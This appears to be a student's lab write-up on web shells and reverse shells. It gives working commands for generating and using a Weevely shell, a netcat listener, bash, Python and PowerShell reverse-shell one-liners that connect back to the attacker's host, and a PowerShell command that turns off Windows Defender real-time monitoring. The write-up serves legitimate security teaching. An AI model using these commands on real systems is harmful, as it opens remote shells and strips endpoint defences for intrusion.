## Weevely
* Weevely encodes tcp transmissions so that web shell traffic is harder to detect.
* To create a new Weevely script run the following command:
  * `weevely generate password filename.php`
  * You will need this password to use the weevely script on the target machine
* Upload the weevely script that was generated to the target machine
* Now execute the script from your machine with the following:
  * `weevely http://10.0.10.12/upload/filename.php password`
* You should now have a shell into the target machine as the apache user. Along with this, the traffic should be encoded and harder to detect.

## Reverse Shells
### Creating a Linux reverse shell
* To create a reverse shell we need to make a listener on our host machine and a reverse shell on the target that sends to the listener on our host.
* To create the listener run the following:
  * `nc -nlv -p 4449`
* Now create the reverse shell on the target machine with the following command:
  * `/bin/bash -i >& /dev/tcp/10.0.0.108/4449 0>&1`
  * The IP address here is our host machine and then the port is the one we are listening on
* Once both are running on the host and target, you should now have a shell on your host machine. This can run commands similar to the web shell, through the apache user.
* If you want to set the listener to run on a certain interface on your host machine use the `-s` flag:
  * `nc -nlv -p 4449 -s 10.0.99.134`
* A reverse shell can be sent to the target as a shell file and then made executable, after this it can just be run. Nearly all of this could be done through a webshell.
* A reverse webshell can also be created with python as opposed to bash. I used the one-liner below to accomplish this:
  * `python -c 'a=__import__;b=a("socket").socket;p=a("subprocess").call;o=a("os").dup2;s=b();s.connect(("10.0.0.1",4242));f=s.fileno;o(f(),0);o(f(),1);o(f(),2);p(["/bin/sh","-i"])'`
* A huge list of reverse shell commands can be found [here](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md#python), this is where I found the one above.

### Create a windows reverse shell
* Creating a windows reverse shell is similar to the above method.
* Start by starting the listener from above on your host system.
* Now, run the following on the windows target via cmd:
  * `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`
* This script will trigger windows defender, which will need to be turned off. This can be done by simply toggling the switches in settings to off for windows defender. 
* Windows defender can also be disabled with PowerShell by running the following: 
  * `Set-MpPreference -DisableRealtimeMonitoring $true`
* Once windows defender is disabled, run the command above again and it should start. You should now have a reverse shell into the windows system on your host machine.

## Reflection

* I found both of these assignments be be very interesting. Stating with the weevely lab, I found that was easier to use and a lot sneakier compared to sending commands through a URL in clear text. All of the commands that were sent were encoded and a bonus of it was not having to change the url every time I wanted to send a different command.

* The reverse shell lab was also very interesting. I didn't have much trouble with any part of the lab, surprisingly. However I did want to look into the windows reverse shells a little more. I was interested in seeing if there was anything out there for reverse shells that are not detected by defender. In my about 30 minutes of research and testing I was unsurprisingly unsuccessful. However, in my research I did find a cool and useful site that generates the code for your reverse shells for you as well as the listener code. No need to replace IPs and ports, just copy and paste. Also there  are a ton of options on the site. [Reverse Shell Generator](https://www.revshells.com/)